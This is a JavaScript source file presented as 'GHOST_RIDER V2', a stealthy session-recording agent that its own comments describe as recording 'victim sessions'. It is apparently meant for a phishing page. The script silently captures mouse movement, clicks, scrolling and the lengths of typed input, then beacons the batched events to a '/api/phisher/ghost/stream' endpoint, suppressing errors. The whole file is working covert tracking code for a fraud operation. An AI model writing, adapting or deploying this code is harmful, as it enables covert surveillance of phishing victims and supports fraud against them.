/**
 * Project GHOST_RIDER V2: Session Recording Agent
 * Uses rrweb-style DOM mutation observation to record victim sessions.
 * Minimal payload for maximum stealth.
 */
(function () {
    // Check if we are in a browser environment
    if (typeof window === 'undefined' || !window.document) return;

    const events = [];
    const MAX_EVENTS_BUFFER = 50;
    const FLUSH_INTERVAL = 3000;
    let sessionId = 'GR-' + Math.random().toString(36).substr(2, 9);

    // Core Recorder Logic (simplified RRWeb concept for stealth)
    // We record mouse moves, clicks, inputs, and scroll
    function recordEvent(type, data) {
        events.push({
            t: type,
            d: data,
            ts: Date.now()
        });

        if (events.length >= MAX_EVENTS_BUFFER) {
            flushEvents();
        }
    }

    function flushEvents() {
        if (events.length === 0) return;

        const payload = [...events];
        events.length = 0; // Clear buffer

        // Asynchronous non-blocking beacon
        if (navigator.sendBeacon) {
            const blob = new Blob([JSON.stringify({ s: sessionId, e: payload })], { type: 'application/json' });
            navigator.sendBeacon('/api/phisher/ghost/stream', blob);
        } else {
            fetch('/api/phisher/ghost/stream', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ s: sessionId, e: payload }),
                keepalive: true
            }).catch(() => { });
        }
    }

    // --- Listeners ---

    // Mouse Movement (throttled)
    let lastMove = 0;
    document.addEventListener('mousemove', e => {
        const now = Date.now();
        if (now - lastMove > 100) { // 100ms throttle
            recordEvent(1, { x: e.clientX, y: e.clientY });
            lastMove = now;
        }
    }, { passive: true });

    // Clicks
    document.addEventListener('click', e => {
        recordEvent(2, {
            x: e.clientX,
            y: e.clientY,
            tg: e.target.tagName,
            id: e.target.id || ''
        });
    }, { passive: true });

    // Inputs
    document.addEventListener('input', e => {
        // Mask actual input values for PII, only track length/interaction
        // unless it's a specific button
        recordEvent(3, {
            tg: e.target.tagName,
            id: e.target.id || '',
            l: e.target.value ? e.target.value.length : 0
        });
    }, { passive: true });

    // Scrolling
    document.addEventListener('scroll', () => {
        recordEvent(4, { y: window.scrollY });
    }, { passive: true });

    // Periodic Flush
    setInterval(flushEvents, FLUSH_INTERVAL);

    // Page Unload
    window.addEventListener('beforeunload', flushEvents);
    window.addEventListener('visibilitychange', () => {
        if (document.hidden) flushEvents();
    });

    console.log("[*] GHOST_RIDER V2: Active");

})();
